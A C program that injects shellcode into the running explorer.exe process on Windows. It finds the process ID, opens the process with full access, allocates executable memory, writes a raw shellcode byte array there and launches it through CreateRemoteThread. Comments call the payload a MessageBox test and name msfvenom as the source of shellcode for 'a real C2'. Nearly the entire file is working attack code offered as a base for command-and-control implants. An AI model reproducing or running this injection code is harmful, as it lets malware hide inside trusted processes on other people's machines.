
#include <windows.h>
#include <stdio.h>
#include <tlhelp32.h>

// Find the Process ID (PID) of explorer.exe
DWORD GetExplorerPID() {
    DWORD pid = 0;
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    PROCESSENTRY32 process;
    process.dwSize = sizeof(PROCESSENTRY32);
    
    if (Process32First(snapshot, &process)) {
        do {
            if (strcmp(process.szExeFile, "explorer.exe") == 0) {
                pid = process.th32ProcessID;
                break;
            }
        } while (Process32Next(snapshot, &process));
    }
    CloseHandle(snapshot);
    return pid;
}

int main() {
    DWORD explorer_pid = GetExplorerPID();
    if (explorer_pid == 0) {
        printf("[-] Could not find explorer.exe\n");
        return 1;
    }
    printf("[+] Found explorer.exe PID: %lu\n", explorer_pid);

    // Open explorer.exe process
    HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, explorer_pid);
    if (hProcess == NULL) {
        printf("[-] OpenProcess failed. Run as Administrator!\n");
        return 1;
    }

    // VERY SIMPLE SHELLCODE (Just for testing injection)
    // This shellcode pops a MessageBox (calc.exe is blocked in newer Windows)
    // In a real C2, you would generate shellcode using msfvenom.
    unsigned char shellcode[] = 
        "\xfc\x48\x81\xe4\xf0\xff\xff\xff\xe8\xd0\x00\x00\x00\x41"
        "\x51\x41\x50\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60"
        "\x3e\x48\x8b\x52\x18\x3e\x48\x8b\x52\x20\x3e\x48\x8b\x72"
        "\x50\x3e\x48\x0f\xb7\x4a\x4a\x4d\x31\xc9\x48\x31\xc0\xac"
        "\x3c\x61\x7c\x02\x2c\x20\x41\xc1\xc9\x0d\x41\x01\xc1\xe2"
        "\xed\x52\x41\x51\x3e\x48\x8b\x52\x20\x3e\x8b\x42\x3c\x48"
        "\x01\xd0\x3e\x8b\x80\x88\x00\x00\x00\x48\x85\xc0\x74\x6f"
        "\x48\x01\xd0\x50\x3e\x8b\x48\x18\x3e\x44\x8b\x40\x20\x49"
        "\x01\xd8\xe3\x5c\x48\xff\xc9\x3e\x41\x8b\x34\x88\x48\x01"
        "\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41\x01"
        "\xc1\x38\xe0\x75\xf1\x3e\x4c\x03\x4c\x24\x08\x45\x39\xd1"
        "\x75\xd6\x58\x3e\x44\x8b\x40\x24\x49\x01\xd8\x66\x3e\x41"
        "\x8b\x0c\x48\x3e\x44\x8b\x40\x1c\x49\x01\xd8\x3e\x41\x8b"
        "\x04\x88\x48\x01\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58"
        "\x41\x59\x41\x5a\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41"
        "\x59\x5a\x3e\x48\x8b\x12\xe9\x49\xff\xff\xff\x5d\x49\xc7"
        "\xc1\x00\x00\x00\x00\x3e\x48\x8d\x95\xfe\x00\x00\x00\x3e"
        "\x4c\x8d\x85\x0b\x01\x00\x00\x48\x31\xc9\x41\xba\x45\x83"
        "\x56\x07\xff\xd5\x48\x31\xc9\x41\xba\xf0\xb5\xa2\x56\xff"
        "\xd5\x48\x31\xc0\x50\x50\x50\x50\x48\x8b\xc8\x48\x8d\x15"
        "\x0b\x00\x00\x00\x48\x8b\x12\x48\x31\xc9\xff\xd2\x48\x31"
        "\xc0\x50\x50\x48\x8d\x15\x0b\x00\x00\x00\x48\x8b\x12\x50"
        "\x48\x31\xc9\xff\xd2\x48\x31\xc0\x50\x48\x8d\x15\x12\x00"
        "\x00\x00\x48\x8b\x12\x50\x48\x31\xc9\xff\xd2\x48\x31\xc0"
        "\x50\x48\x8d\x15\x11\x00\x00\x00\x48\x8b\x12\x50\x48\x31"
        "\xc9\xff\xd2\x48\x31\xc0\x48\x83\xc4\x28\xc3";

    // 1. Allocate memory in explorer.exe
    LPVOID remoteMem = VirtualAllocEx(hProcess, NULL, sizeof(shellcode), MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!remoteMem) {
        printf("[-] VirtualAllocEx failed. Error: %lu\n", GetLastError());
        return 1;
    }
    printf("[+] Allocated memory at %p\n", remoteMem);

    // 2. Write shellcode to the allocated memory
    WriteProcessMemory(hProcess, remoteMem, shellcode, sizeof(shellcode), NULL);
    printf("[+] Shellcode written to target process.\n");

    // 3. Create a remote thread to execute the shellcode
    HANDLE hThread = CreateRemoteThread(hProcess, NULL, 0, (LPTHREAD_START_ROUTINE)remoteMem, NULL, 0, NULL);
    if (hThread == NULL) {
        printf("[-] CreateRemoteThread failed. Error: %lu\n", GetLastError());
    } else {
        printf("[+] Remote thread created! Shellcode executing.\n");
        CloseHandle(hThread);
    }

    CloseHandle(hProcess);
    return 0;
}
